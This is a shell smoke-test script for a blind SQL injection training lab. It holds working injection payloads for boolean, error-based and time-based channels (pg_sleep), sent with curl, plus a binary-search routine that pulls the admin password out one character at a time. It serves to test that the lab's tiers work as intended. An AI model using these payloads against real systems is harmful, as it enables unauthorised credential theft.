# Smoke test for lab 04 (blind SQL injection). Sourced by labs/smoke-test.sh.
# low/medium/high are all solvable; `impossible` is the secure reference (no flag).
#
# There is NO data channel here — the query never returns the secret. We recover the
# admin password (= the injected FLAG) one character at a time by asking yes/no
# questions and reading a *side channel*. Each tier exposes a different channel:
#   low    — CONTENT   : the body says found / not-found  → boolean-based blind
#   medium — ERROR     : a conditional divide-by-zero → HTTP 500 vs 200
#   high   — TIME      : conditional pg_sleep() → slow vs fast response
#   impossible — parameterized: no channel at all → nothing to extract
#
# Any HTTP tool works; sqlmap automates exactly this (see SOLUTION.md). Here we do it
# by hand with a per-character binary search over the printable-ASCII range.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"

# Ask one yes/no question: is ascii(char N of admin's password) > MID ? Returns 0
# (shell true) when the chosen channel signals TRUE, non-zero otherwise.
cond_true() { # base channel N MID
  local B="$1" ch="$2" N="$3" MID="$4"
  local C="ascii(substr((SELECT password FROM users WHERE username='admin'),$N,1)) > $MID"
  case "$ch" in
    content)  # low: WHERE is true → all rows come back → body reports found:true
      curl -s -G --data-urlencode "code=zzz' OR ($C)-- -" "$B/api/track" | grep -q '"found":true' ;;
    error)    # medium: force a divide-by-zero only when the guess is true → HTTP 500
      local code
      code=$(curl -s -o /dev/null -w '%{http_code}' -G \
        --data-urlencode "code=zzz' OR (CASE WHEN ($C) THEN 1/(SELECT 0) ELSE 0 END)=1-- -" "$B/api/track")
      [ "$code" = "500" ] ;;
    time)     # high: sleep only when the guess is true → measurable delay
      local t
      t=$(curl -s -o /dev/null -w '%{time_total}' -G \
        --data-urlencode "code=zzz' OR (CASE WHEN ($C) THEN (SELECT 1 FROM pg_sleep(0.5)) ELSE 1 END)=1-- -" \
        "$B/api/track")
      awk -v t="$t" 'BEGIN { exit !(t + 0 >= 0.4) }' ;;
  esac
}

# Recover the whole flag over the given channel. Binary-search each character across
# printable ASCII [32,126]; stop at '}' (flag terminator) or a dead channel.
extract() { # base channel
  local B="$1" ch="$2" out="" N=1 lo hi mid code
  while [ "$N" -le 80 ]; do
    lo=32; hi=126
    while [ "$lo" -lt "$hi" ]; do
      mid=$(((lo + hi) / 2))
      if cond_true "$B" "$ch" "$N" "$mid"; then lo=$((mid + 1)); else hi=$mid; fi
    done
    code=$lo
    [ "$code" -le 32 ] && break                        # dead channel / past end
    out="$out$(printf "\\$(printf '%03o' "$code")")"
    [ "$code" -eq 125 ] && break                       # '}' → end of flag
    N=$((N + 1))
  done
  printf '%s' "$out"
}

smoke_solve() { # base_url level
  local B="$1" level="$2"
  case "$level" in
    low)        extract "$B" content ;;
    medium)     extract "$B" error ;;
    high)       extract "$B" time ;;
    impossible) extract "$B" content ;;  # parameterized → oracle never fires → empty
  esac
}

# Negatives: prove each tier actually closed the *previous* tier's channel.
#   medium — the low technique (boolean-by-content) must extract nothing.
#   high   — the medium technique (conditional error) must extract nothing.
SMOKE_NEG="medium high"
smoke_block() { # base_url level
  local B="$1" level="$2"
  case "$level" in
    medium) extract "$B" content ;;  # content is normalized → no found:true ever
    high)   extract "$B" error ;;    # errors are swallowed → never a 500
  esac
}
